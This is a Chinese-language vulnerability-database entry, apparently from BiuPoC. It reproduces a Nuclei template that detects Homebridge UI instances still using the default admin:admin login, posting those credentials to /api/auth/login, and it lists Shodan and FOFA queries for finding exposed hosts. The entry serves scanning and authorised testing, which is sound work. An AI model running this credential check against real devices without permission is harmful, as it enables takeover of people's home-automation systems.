---
title: 'homebridge-default-login: Homebridge - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: homebridge
product: Homebridge
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/homebridge-default-login.yaml
biupoc_url: https://poc.biu.life/ti/9DIyB68TUAh42V5EX-E7BIOPCnTjjaqtEfHSsc2PXdhzLk_s9ijKzQrhXRZ-52cLn_unu8Q3qpF1jR2_YCXt6hC2g850gHDW8In0SA
references:
- https://pentest-tools.com/vulnerabilities-exploits/homebridge-default-admin-credentials_29078
- https://github.com/homebridge/homebridge-config-ui-x/blob/latest/README.md
- https://cloud.projectdiscovery.io/?template=homebridge-default-login
- https://github.com/homebridge/homebridge-config-ui-x/issues/385
- https://support.air-q.com/en/support/how-do-i-install-the-homebridge-plugin-raspberry-pi/
- https://medium.com/@gtfunes/homebridge-hub-using-a-raspberry-pi-2c4c679b04fa
- https://s4e.io/tools/homebridge-default-admin-credentials-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/homebridge-default-login.yaml
---

# homebridge-default-login: Homebridge - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9DIyB68TUAh42V5EX-E7BIOPCnTjjaqtEfHSsc2PXdhzLk_s9ijKzQrhXRZ-52cLn_unu8Q3qpF1jR2_YCXt6hC2g850gHDW8In0SA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Homebridge
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Homebridge UI was found using default administrator credentials (admin:admin). An attacker could have gained full access to manage HomeKit accessories, plugins, and server configuration.

## PoC

```yaml
id: homebridge-default-login

info:
  name: Homebridge - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected Homebridge UI was found using default administrator credentials (admin:admin). An attacker could have gained full access to manage HomeKit accessories, plugins, and server configuration.
  reference:
    - https://github.com/homebridge/homebridge
    - https://github.com/homebridge/homebridge-config-ui-x
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-798
  metadata:
    verified: true
    max-request: 1
    vendor: homebridge
    product: homebridge-config-ui-x
    shodan-query: 'http.title:"Homebridge"'
    fofa-query: 'title="Homebridge"'
  tags: default-login,homebridge,iot,vuln

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_any(to_lower(body), "homebridge", "homebridge-config-ui")'
        condition: and

  - raw:
      - |
        POST /api/auth/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 201'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "access_token", "token_type")'
        condition: and
# digest: 4a0a00473045022100d5bc53f74a3ac63b10e3385057d693bff5cf556890166e0d6cda99771f8d12a502203423cf0c8bec1988404fd350d82d702b2d27e994f027ef084ed412ca236b2e04:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_homebridge-default-login-homebridge-default-admin-credentials.yaml`](../../pocs/2026/2026_homebridge-default-login-homebridge-default-admin-credentials.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/homebridge-default-admin-credentials_29078
- https://github.com/homebridge/homebridge-config-ui-x/blob/latest/README.md
- https://cloud.projectdiscovery.io/?template=homebridge-default-login
- https://github.com/homebridge/homebridge-config-ui-x/issues/385
- https://support.air-q.com/en/support/how-do-i-install-the-homebridge-plugin-raspberry-pi/
- https://medium.com/@gtfunes/homebridge-hub-using-a-raspberry-pi-2c4c679b04fa
- https://s4e.io/tools/homebridge-default-admin-credentials-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/homebridge-default-login.yaml
